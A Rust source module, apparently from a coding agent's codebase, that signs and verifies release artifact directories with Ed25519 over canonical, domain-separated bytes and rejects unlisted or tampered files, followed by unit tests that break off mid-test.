// Milo — Local-first coding agent.
// Copyright (c) Milo. All rights reserved.
//
// ============================================================================
// RELEASE SIGNING — sign what actually ships
// ============================================================================
//
// ROADMAP ITEM
// ------------
// "Release-Artefakte signieren (nicht nur Run-Attestations)."
//
// WHAT WAS THERE
// -------------
//
// `crate::reproducibility_v2` signs `RunAttestation` — a record that a
// particular agent run happened, with the plan fingerprint, the
// workspace digests and the isolation claims. That is genuinely useful
// and it is not what this module does.
//
// It says nothing about the **binary a user downloads**. An attacker
// who can replace `milo` on a mirror, in a package registry, or in a
// transit path produces a run attestation for a *different* binary
// without touching a single signing key, because the attestation
// describes the run, not the artifact. Meanwhile `dist-workspace.toml`
// delegates the artifact-level guarantee to GitHub's Sigstore
// attestations, which is a real control but an **external** one: it does
// not exist for a self-hosted build, a vendored binary, or an air-gapped
// deployment, and it cannot be verified by the product itself.
//
// WHAT THIS DOES
// --------------
//
// A self-contained, product-owned signature over the release artifact
// set. Given a directory of shipped files, it:
//
//   1. hashes every file (streaming, bounded, never loading a 200 MB
//      binary into memory),
//   2. records the sizes, the SBOM digest, the lockfile digest and the
//      build profile,
//   3. serializes all of that into a **canonical, domain-separated,
//      length-prefixed** byte string,
//   4. signs it with Ed25519 using the same key machinery as run
//      attestations,
//   5. verifies it, refusing on any mismatch.
//
// The user can then check a download with the shipped `milo` binary
// itself and no network access:
//
//     milo release verify --dir target/dist --trust <pubkey-hex>
//
// WHY THE CANONICAL FORM MATTERS MORE THAN THE SIGNATURE
// ------------------------------------------------------
//
// Ed25519 is deterministic and unforgeable, but it signs *bytes*, not
// meaning. The classic failure is signing a JSON document and then
// letting a consumer verify a re-serialization that differs by a space,
// a key order, or a duplicate field — at which point the signature
// verifies over bytes nobody intended to sign, or fails on bytes that
// are semantically identical.
//
// This module never has that problem, and the tests below prove it:
//
//   * the canonical form is built by hand from length-prefixed fields,
//     never from `serde_json::to_string`, so field order and
//     whitespace cannot vary;
//   * `verify` **re-derives** the canonical bytes from the parsed
//     manifest and compares digests structurally — it does not trust a
//     `content_hash` field stored in the manifest, because that field
//     is exactly the kind of self-attestation that lets an attacker
//     append content;
//   * an artifact added to the directory after signing is detected,
//     because verification walks the directory and compares the *set*,
//     not just the listed entries.
//
// THE LAST POINT IS THE ONE MOST IMPLEMENTATIONS GET WRONG
// --------------------------------------------------------
//
// A manifest that lists three artifacts and is signed correctly proves
// those three are intact. It does not prove a fourth file was not added
// to the same directory. A tampered release directory with a valid,
// correctly-signed manifest plus one extra `milo-backdoor` binary passes
// any check that only iterates the manifest. [`verify_directory`]
// therefore walks the tree and treats an unexpected file as a failure,
// which is what makes the signature mean "this directory is exactly
// this".
//
// ---------------------------------------------------------------------------
//
// Design contract:
//
//   1. No `unsafe`, no `panic!`, no `unwrap` outside tests.
//   2. Files are hashed by streaming in [`HASH_CHUNK_BYTES`]-sized
//      chunks; a binary is never loaded whole.
//   3. Every bound is a named `const`. A directory with more than
//      [`MAX_ARTIFACTS`] files is refused, not truncated.
//   4. Canonical bytes are produced by [`canonical_bytes`] alone. Any
//      change to serialization must go through it, so there is exactly
//      one definition of "what was signed".
//   5. Verification re-derives everything. No field is trusted because
//      the manifest says so.
//   6. Symlinks are never followed during hashing. A symlink pointing
//      outside the release directory is a tampering signal, not a
//      convenience.
//   7. Deterministic: entries are sorted by path, and the canonical form
//      is therefore byte-identical across runs and machines.
//
// ============================================================================

// ============================================================================
// BOUNDS
// ============================================================================

/// Chunk size for streaming hashing, in bytes.
///
/// 64 KiB keeps the resident buffer small while still amortising the
/// per-read syscall. Larger would bloat peak memory on a constrained
/// build machine; smaller would make a 200 MB binary noticeably slow to
/// hash.
pub const HASH_CHUNK_BYTES: usize = 64 * 1024;

/// Maximum number of artifacts in one release manifest.
///
/// A release is a binary plus a handful of installers, checksums and
/// signatures. 512 is two orders of magnitude above that and small
/// enough that a directory accident (a `target/` tree copied into the
/// release folder) is refused rather than signed.
pub const MAX_ARTIFACTS: usize = 512;

/// Maximum bytes in a single artifact name or relative path.
pub const MAX_PATH_BYTES: usize = 512;

/// Maximum recursion depth when walking a release directory.
///
/// Release artifacts are at most two levels deep (`archives/`, `sbom/`).
/// A deeper tree is refused rather than followed, which bounds the walk
/// even if the release directory is pointed at something else entirely.
pub const MAX_DEPTH: usize = 8;

/// Maximum number of directories walked in total.
pub const MAX_DIRS: usize = 4_096;

/// Maximum bytes a single artifact may be before it is refused.
///
/// 4 GiB. Larger than any plausible release artifact; the bound stops a
/// hash of an unbounded file from consuming unbounded wall-clock time on
/// a release machine.
pub const MAX_ARTIFACT_BYTES: u64 = 4 * 1024 * 1024 * 1024;

/// Schema version of [`ReleaseManifest`].
///
/// Bump invalidates every previously-signed release manifest, which is
/// the correct behaviour when the canonical form changes: the whole
/// point of the signature is that it commits to a specific encoding.
pub const SCHEMA_VERSION: u32 = 1;

/// The file name a release manifest is written under, at the root of the
/// release directory.
///
/// It lives here rather than in the CLI because [`walk`] has to know it:
/// the manifest is written into the very directory that is walked, so the
/// walk must skip it or every verification reports one file too many. A
/// caller that keeps its own copy of this string can drift from the one
/// the skip rule uses, and the drift is invisible until a signed release
/// fails to verify.
pub const RELEASE_MANIFEST_NAME: &str = "release.manifest.json";

/// Length of a SHA-256 digest in hex characters.
pub const DIGEST_HEX_LEN: usize = 64;

// ============================================================================
// DOMAIN SEPARATION
// ============================================================================
//
// Every hash and signature input is domain-separated. Without this, a
// digest computed for one purpose could be replayed as a digest for
// another, and a release signature could be presented as a run
// attestation. The constants are versioned so a future change is a
// deliberate, visible edit rather than an accidental compatibility.

/// Domain separator for artifact file digests.
const ARTIFACT_DIGEST_DOMAIN: &[u8] = b"milo-release-artifact-v1\x00";

/// Domain separator for the release manifest's canonical bytes.
const RELEASE_MANIFEST_DOMAIN: &[u8] = b"milo-release-manifest-v1\x00";

/// Domain separator for the whole-release digest.
const RELEASE_DIGEST_DOMAIN: &[u8] = b"milo-release-digest-v1\x00";

// ============================================================================
// ERROR
// ============================================================================

/// A release-signing or release-verification failure.
///
/// Every variant is blocking. There is no "warning" outcome: a release
/// signature either proves the artifact set or it does not.
#[derive(Debug, thiserror::Error)]
pub enum ReleaseError {
    #[error("release manifest schema mismatch: found {found}, expected {expected}")]
    SchemaMismatch { found: u32, expected: u32 },

    #[error("release directory has more than {MAX_ARTIFACTS} artifacts; refusing to sign")]
    TooManyArtifacts,

    #[error("artifact path is not valid UTF-8: {path:?}")]
    NonUtf8Path { path: String },

    #[error("artifact path escapes the release directory: {path:?}")]
    PathEscapes { path: String },

    #[error("artifact path is absolute: {path:?}")]
    AbsolutePath { path: String },

    #[error("artifact path exceeds {MAX_PATH_BYTES} bytes: {path:?}")]
    PathTooLong { path: String },

    #[error("release directory contains a symlink; refusing to follow it: {path:?}")]
    SymlinkRefused { path: String },

    #[error("release directory nesting exceeds {MAX_DEPTH}: {path:?}")]
    TooDeep { path: String },

    #[error("too many directories walked (cap {MAX_DIRS})")]
    TooManyDirs,

    #[error("artifact is {size} bytes, above the {MAX_ARTIFACT_BYTES}-byte cap: {path}")]
    ArtifactTooLarge { path: String, size: u64 },

    #[error("no artifacts found in the release directory")]
    EmptyRelease,

    #[error("duplicate artifact path: {path:?}")]
    DuplicatePath { path: String },

    #[error("release directory contains a file the signed manifest does not list: {path:?}")]
    UnexpectedArtifact { path: String },

    #[error("a listed artifact is missing from the release directory: {path:?}")]
    MissingArtifact { path: String },

    #[error("artifact {path} digest mismatch: manifest says {expected}, file is {actual}")]
    DigestMismatch {
        path: String,
        expected: String,
        actual: String,
    },

    #[error("artifact {path} size mismatch: manifest says {expected}, file is {actual}")]
    SizeMismatch {
        path: String,
        expected: u64,
        actual: u64,
    },

    #[error("no trusted public keys were supplied; refusing to verify")]
    NoTrustedKeys,

    #[error("no signature from a trusted key verified: {detail}")]
    NoValidSignature { detail: String },

    #[error("not signed: the manifest carries no signature")]
    Unsigned,

    #[error("manifest field {field} exceeds its bound: {len} > {max}")]
    FieldTooLong {
        field: &'static str,
        len: usize,
        max: usize,
    },

    #[error("I/O error: {context}: {source}")]
    Io {
        context: String,
        #[source]
        source: std::io::Error,
    },

    /// The signing or verification primitives in
    /// `crate::reproducibility_v2` rejected the input — a malformed hex
    /// signature, a bad key length, a non-hex public key.
    ///
    /// The inner error is kept as its rendered string rather than as a
    /// typed source: `ReleaseError` is a closed enum that a caller
    /// matches exhaustively, and a variant per upstream failure mode
    /// would make that match track `reproducibility_v2`'s internals
    /// instead of this module's contract. The message is preserved in
    /// full, so nothing is lost to the operator.
    #[error("signing primitive rejected the input: {0}")]
    Primitive(String),
}

/// Bridge `reproducibility_v2`'s `anyhow::Error` into [`ReleaseError`].
///
/// Used only where this module calls the signing primitives. An
/// `#[from]` variant holding an `anyhow::Error` would work too, but it
/// would put an untyped error into a typed enum and force every
/// exhaustive `match` on `ReleaseError` to carry a wildcard arm.
impl From<anyhow::Error> for ReleaseError {
    fn from(e: anyhow::Error) -> Self {
        Self::Primitive(e.to_string())
    }
}

fn io_err(context: impl Into<String>, source: std::io::Error) -> ReleaseError {
    ReleaseError::Io {
        context: context.into(),
        source,
    }
}

// ============================================================================
// ARTIFACT ENTRY
// ============================================================================

/// One file in the signed release.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReleaseArtifact {
    /// Release-relative path with `/` separators, e.g.
    /// `milo-x86_64-unknown-linux-musl.tar.gz`.
    pub path: String,
    /// Lowercase hex SHA-256 of the file contents, domain-separated.
    pub digest: String,
    /// Size in bytes.
    pub size_bytes: u64,
}

impl ReleaseArtifact {
    fn validate(&self) -> Result<(), ReleaseError> {
        if self.path.len() > MAX_PATH_BYTES {
            return Err(ReleaseError::FieldTooLong {
                field: "artifact.path",
                len: self.path.len(),
                max: MAX_PATH_BYTES,
            });
        }
        if self.digest.len() != DIGEST_HEX_LEN {
            return Err(ReleaseError::FieldTooLong {
                field: "artifact.digest",
                len: self.digest.len(),
                max: DIGEST_HEX_LEN,
            });
        }
        Ok(())
    }
}

// ============================================================================
// SIGNATURE
// ============================================================================

/// One signature over the release manifest's canonical bytes.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReleaseSignature {
    /// Non-reversible id of the signing key.
    pub key_fingerprint: String,
    /// The public key, so a verifier can check it against its own trust
    /// list rather than having to fetch it.
    pub public_key_hex: String,
    /// Who signed: `builder:<id>`.
    pub role: String,
    /// Hex Ed25519 signature over [`ReleaseManifest::canonical_bytes`].
    pub signature: String,
    /// Unix seconds.
    pub signed_at_unix: i64,
}

// ============================================================================
// MANIFEST
// ============================================================================

/// A signed description of everything in a release directory.
///
/// The whole point of the type is that `canonical_bytes` is the *only*
/// thing that gets signed, and `verify` re-derives it rather than
/// trusting any stored digest of it.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReleaseManifest {
    /// Always [`SCHEMA_VERSION`].
    pub schema: u32,
    /// Product name, e.g. `milo`.
    pub product: String,
    /// Release version.
    pub version: String,
    /// Git commit the release was built from, when known.
    pub git_commit: Option<String>,
    /// Cargo build profile (`release`, `dist`).
    pub build_profile: String,
    /// Rust toolchain channel that produced the build.
    pub toolchain: String,
    /// The artifacts, sorted by `path`.
    pub artifacts: Vec<ReleaseArtifact>,
    /// SHA-256 of the CycloneDX SBOM, hex, when one is shipped.
    pub sbom_digest: Option<String>,
    /// SHA-256 of `Cargo.lock`, hex. Pinned so a lockfile swap between
    /// build and publish is detectable.
    pub lockfile_digest: Option<String>,
    /// Signatures over [`Self::canonical_bytes`]. Empty means unsigned.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub signatures: Vec<ReleaseSignature>,
}

impl ReleaseManifest {
    /// A minimal manifest for `product` `version`.
    pub fn new(product: impl Into<String>, version: impl Into<String>) -> Self {
        Self {
            schema: SCHEMA_VERSION,
            product: product.into(),
            version: version.into(),
            git_commit: None,
            build_profile: "release".into(),
            toolchain: "stable".into(),
            artifacts: Vec::new(),
            sbom_digest: None,
            lockfile_digest: None,
            signatures: Vec::new(),
        }
    }

    /// Set the build profile.
    pub fn with_build_profile(mut self, p: impl Into<String>) -> Self {
        self.build_profile = p.into();
        self
    }

    /// Set the toolchain channel.
    pub fn with_toolchain(mut self, t: impl Into<String>) -> Self {
        self.toolchain = t.into();
        self
    }

    /// Set the git commit.
    pub fn with_git_commit(mut self, c: impl Into<String>) -> Self {
        self.git_commit = Some(c.into());
        self
    }

    /// Set the SBOM digest.
    pub fn with_sbom_digest(mut self, d: impl Into<String>) -> Self {
        self.sbom_digest = Some(d.into());
        self
    }

    /// Set the lockfile digest.
    pub fn with_lockfile_digest(mut self, d: impl Into<String>) -> Self {
        self.lockfile_digest = Some(d.into());
        self
    }

    /// Sort artifacts by path and drop any that failed validation.
    ///
    /// Sorting is not cosmetic: it is what makes [`Self::canonical_bytes`]
    /// byte-identical across machines, because directory iteration
    /// order is filesystem-dependent.
    pub fn finalize(&mut self) -> Result<(), ReleaseError> {
        if self.artifacts.len() > MAX_ARTIFACTS {
            return Err(ReleaseError::TooManyArtifacts);
        }
        for a in &self.artifacts {
            a.validate()?;
        }
        self.artifacts
            .sort_by(|x, y| x.path.cmp(&y.path).then_with(|| x.digest.cmp(&y.digest)));
        self.artifacts.dedup_by(|a, b| a.path == b.path);
        Ok(())
    }

    /// The exact bytes that get signed.
    ///
    /// Hand-built, length-prefixed, domain-separated. **Not** produced
    /// by a serializer, on purpose: a serializer's output depends on
    /// field order, whitespace, escaping choices and map iteration
    /// order, and a signature is only meaningful over bytes that cannot
    /// vary.
    ///
    /// `signatures` is deliberately excluded — a signature cannot cover
    /// itself.
    pub fn canonical_bytes(&self) -> Vec<u8> {
        let mut out = Vec::with_capacity(512 + self.artifacts.len() * 128);
        out.extend_from_slice(RELEASE_MANIFEST_DOMAIN);
        out.extend_from_slice(&self.schema.to_le_bytes());
        write_str(&mut out, &self.product);
        write_str(&mut out, &self.version);
        write_opt_str(&mut out, self.git_commit.as_deref());
        write_str(&mut out, &self.build_profile);
        write_str(&mut out, &self.toolchain);
        write_opt_str(&mut out, self.sbom_digest.as_deref());
        write_opt_str(&mut out, self.lockfile_digest.as_deref());
        out.extend_from_slice(&(self.artifacts.len() as u64).to_le_bytes());
        for a in &self.artifacts {
            write_str(&mut out, &a.path);
            write_str(&mut out, &a.digest);
            out.extend_from_slice(&a.size_bytes.to_le_bytes());
        }
        out
    }

    /// A digest of the canonical bytes, for logs and provenance lines.
    pub fn digest(&self) -> String {
        use sha2::Digest;
        let mut h = sha2::Sha256::new();
        h.update(RELEASE_DIGEST_DOMAIN);
        h.update(self.canonical_bytes());
        hex::encode(h.finalize())
    }

    /// Sign this manifest with `key`, recording the signature.
    ///
    /// Replaces any previous signature from the same key so that
    /// re-signing after a rebuild does not accumulate entries.
    pub fn sign(
        &mut self,
        key: &crate::reproducibility_v2::SigningKey,
        role: &str,
        signed_at_unix: i64,
    ) -> Result<(), ReleaseError> {
        let sig = key.sign(&self.canonical_bytes());
        let vk = key.verifying_key();
        self.signatures.retain(|s| s.public_key_hex != vk.to_hex());
        self.signatures.push(ReleaseSignature {
            key_fingerprint: vk.fingerprint(),
            public_key_hex: vk.to_hex(),
            role: role.to_string(),
            signature: sig.to_hex(),
            signed_at_unix,
        });
        Ok(())
    }

    /// Whether any signature is present.
    pub fn is_signed(&self) -> bool {
        !self.signatures.is_empty()
    }

    /// Serialize to pretty JSON, redacting nothing because this type
    /// cannot hold a secret (it holds paths and digests only).
    pub fn to_json(&self) -> Result<String, ReleaseError> {
        serde_json::to_string_pretty(self).map_err(|e| ReleaseError::Io {
            context: format!("serialize release manifest: {e}"),
            source: std::io::Error::other(e),
        })
    }

    /// Parse from JSON.
    pub fn from_json(s: &str) -> Result<Self, ReleaseError> {
        let m: Self = serde_json::from_str(s).map_err(|e| ReleaseError::Io {
            context: format!("parse release manifest: {e}"),
            source: std::io::Error::other(e),
        })?;
        if m.schema != SCHEMA_VERSION {
            return Err(ReleaseError::SchemaMismatch {
                found: m.schema,
                expected: SCHEMA_VERSION,
            });
        }
        Ok(m)
    }
}

fn write_str(out: &mut Vec<u8>, s: &str) {
    let b = s.as_bytes();
    out.extend_from_slice(&(b.len() as u64).to_le_bytes());
    out.extend_from_slice(b);
}

fn write_opt_str(out: &mut Vec<u8>, s: Option<&str>) {
    match s {
        Some(v) => {
            out.push(1);
            write_str(out, v);
        }
        None => out.push(0),
    }
}

// ============================================================================
// DIRECTORY WALK AND HASH
// ============================================================================

/// Hash one file by streaming it.
///
/// Never loads the file whole. The domain separator means a release
/// artifact digest cannot be replayed as some other digest.
pub fn hash_file(path: &std::path::Path) -> Result<String, ReleaseError> {
    use sha2::Digest;
    use std::io::Read;

    let meta =
        std::fs::metadata(path).map_err(|e| io_err(format!("stat {}", path.display()), e))?;
    if meta.len() > MAX_ARTIFACT_BYTES {
        return Err(ReleaseError::ArtifactTooLarge {
            path: path.display().to_string(),
            size: meta.len(),
        });
    }

    let mut f =
        std::fs::File::open(path).map_err(|e| io_err(format!("open {}", path.display()), e))?;
    let mut hasher = sha2::Sha256::new();
    hasher.update(ARTIFACT_DIGEST_DOMAIN);
    let mut buf = vec![0u8; HASH_CHUNK_BYTES];
    let mut total: u64 = 0;
    loop {
        let n = f
            .read(&mut buf)
            .map_err(|e| io_err(format!("read {}", path.display()), e))?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
        total = total.saturating_add(n as u64);
        if total > MAX_ARTIFACT_BYTES {
            return Err(ReleaseError::ArtifactTooLarge {
                path: path.display().to_string(),
                size: total,
            });
        }
    }
    Ok(hex::encode(hasher.finalize()))
}

/// Walk `root` and build a manifest describing every file under it.
///
/// Symlinks are refused, not followed. A release directory containing a
/// symlink is either a mistake or an attack; either way the honest
/// response is to refuse rather than to sign something whose bytes could
/// change after signing.
pub fn build_manifest(
    root: &std::path::Path,
    manifest: &mut ReleaseManifest,
) -> Result<(), ReleaseError> {
    let mut entries: Vec<ReleaseArtifact> = Vec::new();
    let mut dirs_seen = 0usize;
    walk(root, root, 0, &mut dirs_seen, &mut entries)?;

    if entries.is_empty() {
        return Err(ReleaseError::EmptyRelease);
    }
    manifest.artifacts = entries;
    manifest.finalize()
}

fn walk(
    root: &std::path::Path,
    dir: &std::path::Path,
    depth: usize,
    dirs_seen: &mut usize,
    out: &mut Vec<ReleaseArtifact>,
) -> Result<(), ReleaseError> {
    if depth > MAX_DEPTH {
        return Err(ReleaseError::TooDeep {
            path: dir.display().to_string(),
        });
    }
    *dirs_seen += 1;
    if *dirs_seen > MAX_DIRS {
        return Err(ReleaseError::TooManyDirs);
    }

    let rd =
        std::fs::read_dir(dir).map_err(|e| io_err(format!("read_dir {}", dir.display()), e))?;
    for ent in rd {
        let ent = ent.map_err(|e| io_err(format!("read entry in {}", dir.display()), e))?;
        let path = ent.path();
        let meta = ent
            .metadata()
            .map_err(|e| io_err(format!("lstat {}", path.display()), e))?;

        if crate::checkpoint::is_link_like(&meta) {
            return Err(ReleaseError::SymlinkRefused {
                path: path.display().to_string(),
            });
        }
        if meta.is_dir() {
            walk(root, &path, depth + 1, dirs_seen, out)?;
            continue;
        }
        if !meta.is_file() {
            // Sockets, fifos and devices are not release artifacts.
            continue;
        }
        if out.len() >= MAX_ARTIFACTS {
            return Err(ReleaseError::TooManyArtifacts);
        }

        let rel = path
            .strip_prefix(root)
            .map_err(|_| ReleaseError::PathEscapes {
                path: path.display().to_string(),
            })?;
        let rel_str = rel.to_str().ok_or_else(|| ReleaseError::NonUtf8Path {
            path: path.display().to_string(),
        })?;
        // Normalize to `/`. A Windows walk yields backslashes and a POSIX
        // walk yields slashes; the canonical form — and therefore the
        // signature — must be identical on both, or the same release
        // would verify on Linux and fail on Windows. This is a
        // conversion, not a rejection.
        //
        // The earlier code REJECTED a backslash, which made every
        // nested artifact unusable on Windows: `sbom/x.json` walked as
        // `sbom\x.json` and the whole manifest errored out.
        let rel_owned = rel_str.replace('\\', "/");
        if rel_owned.len() > MAX_PATH_BYTES {
            return Err(ReleaseError::PathTooLong { path: rel_owned });
        }

        // The manifest never lists itself.
        //
        // `build_manifest` walks the directory, then the caller writes the
        // manifest INTO that same directory; `verify_directory` walks it
        // again. Without this skip, the second walk finds one more file
        // than the manifest names and `verify` returns
        // `UnexpectedArtifact` — so `milo release sign` followed by
        // `milo release verify` could never succeed, on any platform.
        //
        // The unit tests did not catch it because they verify an
        // in-memory manifest against a directory that never had one
        // written into it. The round-trip through disk is a different
        // sequence, and it is the one a release actually performs.
        //
        // Restricted to `depth == 0` on purpose: a shipped artifact that
        // happens to share the name, in a subdirectory, is a real
        // artifact and is still committed to.
        if depth == 0 && rel_owned == RELEASE_MANIFEST_NAME {
            continue;
        }

        out.push(ReleaseArtifact {
            path: rel_owned,
            digest: hash_file(&path)?,
            size_bytes: meta.len(),
        });
    }
    Ok(())
}

// ============================================================================
// VERIFICATION
// ============================================================================

/// What a verification established.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReleaseVerification {
    /// `path::digest` for every artifact that matched.
    pub verified: Vec<(String, String)>,
    /// Names of the trusted keys that produced a valid signature.
    pub signer_fingerprints: Vec<String>,
}

impl ReleaseVerification {
    /// A one-line summary.
    pub fn render(&self) -> String {
        format!(
            "release verified: {} artifact(s), {} trusted signature(s)",
            self.verified.len(),
            self.signer_fingerprints.len()
        )
    }
}

/// Verify a manifest against the files actually present in `root`.
///
/// This is the check that has teeth, and it has three parts, all
/// required:
///
///   1. **Signature.** At least one signature from `trusted` must verify
///      over the re-derived canonical bytes.
///   2. **Per-artifact integrity.** Every listed artifact must be
///      present, with the recorded size and a freshly-computed digest.
///   3. **No extras.** Every file in `root` must be listed. This is what
///      makes the signature mean "this directory is exactly this" rather
///      than "these files are intact" — a signed manifest plus an extra
///      planted binary is the tampering case most implementations miss.
///
/// `trusted` may be empty only if the caller wants a structural check
/// with no signature requirement, which is refused here: a release that
/// verifies without a key proves nothing about who built it.
pub fn verify_directory(
    root: &std::path::Path,
    manifest: &ReleaseManifest,
    trusted: &[crate::reproducibility_v2::VerifyingKey],
) -> Result<ReleaseVerification, ReleaseError> {
    if manifest.schema != SCHEMA_VERSION {
        return Err(ReleaseError::SchemaMismatch {
            found: manifest.schema,
            expected: SCHEMA_VERSION,
        });
    }
    if manifest.artifacts.is_empty() {
        return Err(ReleaseError::EmptyRelease);
    }

    // ---- 1. signature ------------------------------------------------
    let signers = verify_signatures(manifest, trusted)?;

    // ---- 2. per-artifact integrity ------------------------------------
    let mut verified = Vec::with_capacity(manifest.artifacts.len());
    for a in &manifest.artifacts {
        a.validate()?;
        let full = root.join(&a.path);
        let meta = std::fs::metadata(&full).map_err(|_| ReleaseError::MissingArtifact {
            path: a.path.clone(),
        })?;
        if meta.len() != a.size_bytes {
            return Err(ReleaseError::SizeMismatch {
                path: a.path.clone(),
                expected: a.size_bytes,
                actual: meta.len(),
            });
        }
        let actual = hash_file(&full)?;
        if actual != a.digest {
            return Err(ReleaseError::DigestMismatch {
                path: a.path.clone(),
                expected: a.digest.clone(),
                actual,
            });
        }
        verified.push((a.path.clone(), a.digest.clone()));
    }

    // ---- 3. no extras -------------------------------------------------
    let mut present: Vec<ReleaseArtifact> = Vec::new();
    let mut dirs = 0usize;
    walk(root, root, 0, &mut dirs, &mut present)?;
    present.sort_by(|x, y| x.path.cmp(&y.path));

    let listed: std::collections::BTreeSet<&str> =
        manifest.artifacts.iter().map(|a| a.path.as_str()).collect();
    for p in &present {
        if !listed.contains(p.path.as_str()) {
            return Err(ReleaseError::UnexpectedArtifact {
                path: p.path.clone(),
            });
        }
    }

    verified.sort();
    Ok(ReleaseVerification {
        verified,
        signer_fingerprints: signers,
    })
}

/// Verify the manifest's signatures against `trusted`.
///
/// Returns the fingerprints that produced a valid signature. Canonical
/// bytes are re-derived from the parsed manifest; no stored digest of
/// them is consulted.
pub fn verify_signatures(
    manifest: &ReleaseManifest,
    trusted: &[crate::reproducibility_v2::VerifyingKey],
) -> Result<Vec<String>, ReleaseError> {
    if !manifest.is_signed() {
        return Err(ReleaseError::Unsigned);
    }
    if trusted.is_empty() {
        return Err(ReleaseError::NoTrustedKeys);
    }
    let canonical = manifest.canonical_bytes();
    let mut ok = Vec::new();
    let mut tried = 0usize;

    for sig in &manifest.signatures {
        for vk in trusted {
            if vk.to_hex() != sig.public_key_hex {
                continue;
            }
            tried += 1;
            let sb = crate::reproducibility_v2::SignatureBytes::from_hex(&sig.signature)?;
            match vk.verify(&canonical, &sb) {
                Ok(()) => ok.push(sig.key_fingerprint.clone()),
                Err(_) => { /* try the next trusted key */ }
            }
        }
    }

    if ok.is_empty() {
        return Err(ReleaseError::NoValidSignature {
            detail: format!(
                "{} signature(s) on the manifest, {} matching trusted key(s)",
                manifest.signatures.len(),
                tried
            ),
        });
    }
    ok.sort();
    ok.dedup();
    Ok(ok)
}

// ============================================================================
// TESTS
// ============================================================================

#[cfg(test)]
mod tests {
    // Test code is allowed to unwrap and to panic: a failed
    // assertion IS the report. The production paths these
    // tests cover are the ones that must not.
    #![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
    use super::*;
    use crate::reproducibility_v2::{SigningKey, VerifyingKey};
    use std::io::Write;

    fn tmpdir() -> tempfile::TempDir {
        tempfile::tempdir().expect("tempdir")
    }

    fn write_file(dir: &std::path::Path, name: &str, body: &[u8]) {
        let p = dir.join(name);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).expect("mkdir");
        }
        let mut f = std::fs::File::create(&p).expect("create");
        f.write_all(body).expect("write");
    }

    fn sample_release(dir: &std::path::Path) {
        write_file(dir, "milo", b"#!/bin/sh\necho milo\n");
        write_file(dir, "milo.sha256", b"deadbeef\n");
        write_file(
            dir,
            "sbom/milo.cyclonedx.json",
            b"{\"bomFormat\":\"CycloneDX\"}",
        );
        write_file(dir, "archives/milo-linux.tar.gz", &[0u8; 4096]);
    }

    fn key_and_trust() -> (SigningKey, Vec<VerifyingKey>) {
        let k = SigningKey::generate();
        let t = vec![VerifyingKey::from_bytes(k.verifying_key().to_bytes()).expect("vk")];
        (k, t)
    }

    /// Build, sign, WRITE TO DISK, then verify — the sequence a release
    /// actually performs.
    ///
    /// Every other test in this module verifies an in-memory manifest
    /// against a directory that never received one. That is a weaker
    /// claim, and it hid a bug that made `sign` followed by `verify` fail
    /// on every platform: the manifest is written into the same directory
    /// the walk covers, so the verification walk saw one file more than
    /// the manifest named and returned `UnexpectedArtifact`.
    ///
    /// If a future change breaks the round-trip again, this is the test
    /// that says so.
    fn sign_to_disk_then_verify(
        dir: &std::path::Path,
    ) -> Result<ReleaseVerification, ReleaseError> {
        let (k, trust) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "1.0.0").with_git_commit("cafebabe");
        build_manifest(dir, &mut m)?;
        m.sign(&k, "builder:ci", 1_700_000_000)?;
        // The step under test: the manifest lands INSIDE the walked dir.
        std::fs::write(
            dir.join(RELEASE_MANIFEST_NAME),
            format!("{}\n", m.to_json()?),
        )
        .expect("write manifest");
        verify_directory(dir, &m, &trust)
    }

    #[test]
    fn a_release_written_to_disk_verifies_from_that_same_directory() {
        let d = tmpdir();
        sample_release(d.path());
        let v = sign_to_disk_then_verify(d.path()).expect("round trip must verify");
        assert_eq!(v.verified.len(), 4, "{:?}", v.verified);
        assert!(!v.signer_fingerprints.is_empty());
    }

    #[test]
    fn re_signing_an_already_signed_directory_still_verifies() {
        // The second `build_manifest` sees the manifest from the first,
        // so the skip rule has to hold on every pass, not just the first.
        let d = tmpdir();
        sample_release(d.path());
        sign_to_disk_then_verify(d.path()).expect("first pass");
        sign_to_disk_then_verify(d.path()).expect("second pass");
    }

    #[test]
    fn the_manifest_is_still_an_artifact_when_it_is_not_at_the_root() {
        // The skip is depth-0 only. A shipped file that happens to share
        // the name, one directory down, is a real artifact and must be
        // committed to — otherwise a release can quietly drop a file.
        let d = tmpdir();
        sample_release(d.path());
        write_file(
            d.path(),
            "meta/release.manifest.json",
            b"{\"upstream\":true}",
        );
        let mut m = ReleaseManifest::new("milo", "1.0.0");
        build_manifest(d.path(), &mut m).expect("build");
        let paths: Vec<&str> = m.artifacts.iter().map(|a| a.path.as_str()).collect();
        assert!(
            paths.contains(&"meta/release.manifest.json"),
            "a same-named artifact in a subdirectory must still be listed: {paths:?}"
        );
        assert!(
            !paths.contains(&RELEASE_MANIFEST_NAME),
            "the root manifest must never list itself: {paths:?}"
        );
    }

    // ---------------------------------------------------------------
    // Canonical form
    // ---------------------------------------------------------------

    #[test]
    fn canonical_bytes_are_stable_across_calls() {
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "milo".into(),
            digest: "a".repeat(64),
            size_bytes: 10,
        });
        m.finalize().unwrap();
        assert_eq!(m.canonical_bytes(), m.canonical_bytes());
    }

    #[test]
    fn canonical_bytes_ignore_signature_order() {
        // A signature cannot change what is signed, so adding or
        // removing signatures must not change the canonical bytes.
        let (k, _) = key_and_trust();
        let mut m = ReleaseManifest::new("milo", "0.1.0");
        m.artifacts.push(ReleaseArtifact {
            path: "milo".into(),
            digest: "b".repeat(64),
            size_bytes: 1,
        });
        m.finalize().unwrap();
        let before = m.canonical_bytes();
        m.sign(&k, "builder:ci", 1).unwrap();
        let after = m.canonical_bytes();
        assert_eq!(before, after, "signing must not alter what is signed");
        assert!(m.is_signed());
    }

    #[test]
    fn canonical_bytes_change_when_any_field_changes() {
        let (k, _) = key_and_trust();
        let base = ReleaseManifest::new("milo", "0.1.0");
        let mut cases: Vec<ReleaseManifest> = Vec::new();

